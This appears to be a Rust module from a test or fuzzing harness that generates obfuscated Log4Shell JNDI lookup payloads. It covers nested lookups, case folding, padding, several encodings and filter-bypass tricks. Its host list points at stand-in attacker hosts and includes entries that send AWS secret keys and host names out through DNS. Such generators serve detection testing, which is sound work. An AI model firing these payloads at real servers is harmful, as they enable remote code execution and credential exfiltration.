//! Log4Shell variants built from Log4j's lookup grammar: `${prefix:name}`, nested to any
//! depth, with a default after `:-`, and the lookups that resolve to a chosen text
//! (`lower`, `upper`, a default of an unset name, `date` with a quoted literal) spelling
//! out `jndi`, the `:` after it and the protocol; empty lookups as padding; the case of
//! every letter; the protocols and hosts; the encodings of the lookup's syntax; and the
//! text around it.

use crate::harness::{LOCS, Loc, Rng};

/// How a piece of the lookup (`jndi`, its `:`, the protocol) is spelled out.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Obf {
    /// `${lower:j}`
    Lower,
    /// `${upper:j}`
    Upper,
    /// `${::-j}`: an empty name, its default
    Default,
    /// `${env:NOPE:-j}`
    EnvDefault,
    /// `${sys:no.such:-j}`
    SysDefault,
    /// `${k8s:k5:-j}`, `${main:\k5:-j}`: any prefix, an unset name, its default
    OtherDefault,
    /// `${date:'j'}`: a date format of a quoted literal
    Date,
    /// `${upper:ı}` (dotless i, upper-cased to `I`), `${upper:ſ}` (long s, `S`)
    CaseFold,
    /// each level a different one of the above
    Mixed,
}

pub(crate) const OBFS: [Obf; 9] = [
    Obf::Lower,
    Obf::Upper,
    Obf::Default,
    Obf::EnvDefault,
    Obf::SysDefault,
    Obf::OtherDefault,
    Obf::Date,
    Obf::CaseFold,
    Obf::Mixed,
];

/// Which pieces are spelled out with lookups.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Scope {
    /// `${jndi:ldap://…}`
    None,
    /// `jndi`
    Prefix,
    /// `jndi` and the `:` after it
    PrefixColon,
    /// the protocol alone
    Protocol,
    /// `jndi`, `:` and the protocol
    All,
}

pub(crate) const SCOPES: [Scope; 5] = [
    Scope::None,
    Scope::Prefix,
    Scope::PrefixColon,
    Scope::Protocol,
    Scope::All,
];

/// How a word is cut into the pieces that are spelled out.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Chunk {
    /// one letter (`${::-j}ndi`)
    One,
    /// every letter (`${::-j}${::-n}${::-d}${::-i}`)
    Each,
    /// the whole word (`${::-jndi}`)
    Whole,
    /// two halves (`${::-jn}${::-di}`)
    Halves,
}

pub(crate) const CHUNKS: [Chunk; 4] = [Chunk::One, Chunk::Each, Chunk::Whole, Chunk::Halves];

/// Lookups that resolve to nothing, between the letters left plain.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Pad {
    None,
    /// `${::-}`
    Default,
    /// `${lower:}`
    Lower,
    /// `${env:NOPE:-}`
    Env,
    /// `${sys:sun.cpu.isalist}`: a property of the JVM that is empty (outside Solaris)
    Property,
}

pub(crate) const PADS: [Pad; 5] = [Pad::None, Pad::Default, Pad::Lower, Pad::Env, Pad::Property];

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Case {
    Lower,
    Upper,
    Mixed,
}

pub(crate) const CASES: [Case; 3] = [Case::Lower, Case::Upper, Case::Mixed];

pub(crate) const PROTOS: [&str; 10] = [
    "ldap", "ldaps", "rmi", "dns", "iiop", "corba", "nds", "nis", "http", "https",
];

/// The host and path of the lookup: a name, an address, a port, `#` (Log4j 2.15's
/// localhost check), data sent out in the host name.
pub(crate) const HOSTS: [&str; 7] = [
    "attacker.example/a",
    "203.0.113.7/Exploit",
    "203.0.113.7:1389/o=x",
    "127.0.0.1#attacker.example:1389/a",
    "${env:AWS_SECRET_ACCESS_KEY}.attacker.example/a",
    "${sys:java.version}.c7n4x2.callback.example",
    "${hostName}.attacker.example",
];

/// How the lookup's syntax (`$ { } :`) or the whole value is encoded.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Enc {
    Plain,
    /// `%24%7B…%3A…%7D`
    PctSyntax,
    /// every character `%XX`
    PctAll,
    /// `%2524%257B…`
    Double,
    /// `${…`
    Unicode,
    /// `%u0024%u007b…`
    IisU,
    /// `&#36;&#123;…`
    HtmlNum,
    /// `&dollar;&lcub;…`
    HtmlNamed,
}

pub(crate) const ENCS: [Enc; 8] = [
    Enc::Plain,
    Enc::PctSyntax,
    Enc::PctAll,
    Enc::Double,
    Enc::Unicode,
    Enc::IisU,
    Enc::HtmlNum,
    Enc::HtmlNamed,
];

/// The text around the lookup.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Wrap {
    Alone,
    Before,
    After,
    Both,
}

pub(crate) const WRAPS: [Wrap; 4] = [Wrap::Alone, Wrap::Before, Wrap::After, Wrap::Both];

#[derive(Clone, Debug)]
pub(crate) struct Lookup {
    pub(crate) obf: Obf,
    pub(crate) depth: usize,
    pub(crate) scope: Scope,
    pub(crate) chunk: Chunk,
    pub(crate) pad: Pad,
    pub(crate) case: Case,
    pub(crate) proto: &'static str,
    pub(crate) host: &'static str,
    pub(crate) enc: Enc,
    pub(crate) wrap: Wrap,
    pub(crate) loc: Loc,
    /// picks the lookups of `Obf::Mixed` and the letters of `Case::Mixed`
    pub(crate) seed: u64,
}

impl Lookup {
    pub(crate) fn payload(&self) -> String {
        let mut r = Rng(self.seed | 1);
        let (pre, colon, proto) = match self.scope {
            Scope::None => (false, false, false),
            Scope::Prefix => (true, false, false),
            Scope::PrefixColon => (true, true, false),
            Scope::Protocol => (false, false, true),
            Scope::All => (true, true, true),
        };
        let mut s = String::from("${");
        s += &self.word("jndi", pre, &mut r);
        s += &if colon {
            self.spell(":", &mut r)
        } else {
            ":".to_string()
        };
        s += &self.word(self.proto, proto, &mut r);
        s += "://";
        s += self.host;
        s += "}";
        let s = match self.case {
            Case::Lower => s,
            Case::Upper => s.to_ascii_uppercase(),
            Case::Mixed => s
                .chars()
                .map(|c| match r.below(2) {
                    0 => c.to_ascii_uppercase(),
                    _ => c,
                })
                .collect(),
        };
        let s = self.enc.write(&s);
        match self.wrap {
            Wrap::Alone => s,
            Wrap::Before => format!("Mozilla/5.0 {s}"),
            Wrap::After => format!("{s} 1.2.3"),
            Wrap::Both => format!("id-{s}-end"),
        }
    }

    /// `w` with its pieces spelled out by lookups when `obfuscate`, else padded.
    fn word(&self, w: &str, obfuscate: bool, r: &mut Rng) -> String {
        let letters: Vec<String> = w.chars().map(String::from).collect();
        if !obfuscate {
            let pad = match self.pad {
                Pad::None => "",
                Pad::Default => "${::-}",
                Pad::Lower => "${lower:}",
                Pad::Env => "${env:NOPE:-}",
                Pad::Property => "${sys:sun.cpu.isalist}",
            };
            return letters.join(pad);
        }
        match self.chunk {
            Chunk::One => {
                let k = r.below(letters.len());
                let mut out = String::new();
                for (i, l) in letters.iter().enumerate() {
                    out += &if i == k { self.spell(l, r) } else { l.clone() };
                }
                out
            }
            Chunk::Each => letters.iter().map(|l| self.spell(l, r)).collect(),
            Chunk::Whole => self.spell(w, r),
            Chunk::Halves => {
                let (a, b) = w.split_at(w.len() / 2);
                self.spell(a, r) + &self.spell(b, r)
            }
        }
    }

    /// `text` spelled out by `depth` nested lookups of this variant's kind.
    fn spell(&self, text: &str, r: &mut Rng) -> String {
        let mut inner = text.to_string();
        for level in 0..self.depth {
            let obf = match self.obf {
                Obf::Mixed => OBFS[r.below(OBFS.len() - 1)],
                o => o,
            };
            inner = match obf {
                // a date's literal can't hold a lookup: inner levels are lower-cased
                Obf::Date if level == 0 => format!("${{date:'{inner}'}}"),
                Obf::Date | Obf::Lower => format!("${{lower:{inner}}}"),
                Obf::Upper => format!("${{upper:{inner}}}"),
                Obf::Default => format!("${{::-{inner}}}"),
                Obf::EnvDefault => format!("${{env:NOPE_{level}:-{inner}}}"),
                Obf::SysDefault => format!("${{sys:no.such.{level}:-{inner}}}"),
                Obf::OtherDefault if level % 2 == 0 => format!("${{k8s:k5:-{inner}}}"),
                Obf::OtherDefault => format!("${{main:\\k5:-{inner}}}"),
                Obf::CaseFold if level == 0 => {
                    let folded: String = inner
                        .chars()
                        .map(|c| match c {
                            'i' => 'ı',
                            's' => 'ſ',
                            c => c,
                        })
                        .collect();
                    format!("${{upper:{folded}}}")
                }
                Obf::CaseFold | Obf::Mixed => format!("${{upper:{inner}}}"),
            };
        }
        inner
    }
}

impl Enc {
    pub(crate) fn write(self, s: &str) -> String {
        let syntax = |c: char| matches!(c, '$' | '{' | '}' | ':');
        let mut out = String::with_capacity(s.len() * 3);
        for c in s.chars() {
            let n = c as u32;
            match self {
                Enc::Plain => out.push(c),
                Enc::PctSyntax if syntax(c) => out += &format!("%{n:02X}"),
                Enc::PctAll if c.is_ascii() => out += &format!("%{n:02X}"),
                Enc::Double if syntax(c) => out += &format!("%25{n:02X}"),
                Enc::Unicode if syntax(c) => out += &format!("\\u{n:04x}"),
                Enc::IisU if syntax(c) => out += &format!("%u{n:04x}"),
                Enc::HtmlNum if syntax(c) => out += &format!("&#{n};"),
                Enc::HtmlNamed if syntax(c) => {
                    out += match c {
                        '$' => "&dollar;",
                        '{' => "&lcub;",
                        '}' => "&rcub;",
                        _ => "&colon;",
                    }
                }
                _ => out.push(c),
            }
        }
        out
    }
}

pub(crate) fn lookups(n: usize) -> Vec<Lookup> {
    let mut r = Rng(0x9E37_79B9_7F4A_7C15);
    (0..n)
        .map(|_| {
            let loc = r.pick(&LOCS);
            // a `;` ends a cookie: an entity-encoded lookup never reaches anything whole
            // from one, so cookies get the other encodings
            let encs: &[Enc] = match loc {
                Loc::Cookie | Loc::CookieHeader => &ENCS[..6],
                _ => &ENCS,
            };
            Lookup {
                obf: r.pick(&OBFS),
                depth: 1 + r.below(3),
                scope: r.pick(&SCOPES),
                chunk: r.pick(&CHUNKS),
                pad: r.pick(&PADS),
                case: r.pick(&CASES),
                proto: r.pick(&PROTOS),
                host: r.pick(&HOSTS),
                enc: r.pick(encs),
                wrap: r.pick(&WRAPS),
                loc,
                seed: r.below(usize::MAX) as u64,
            }
        })
        .collect()
}
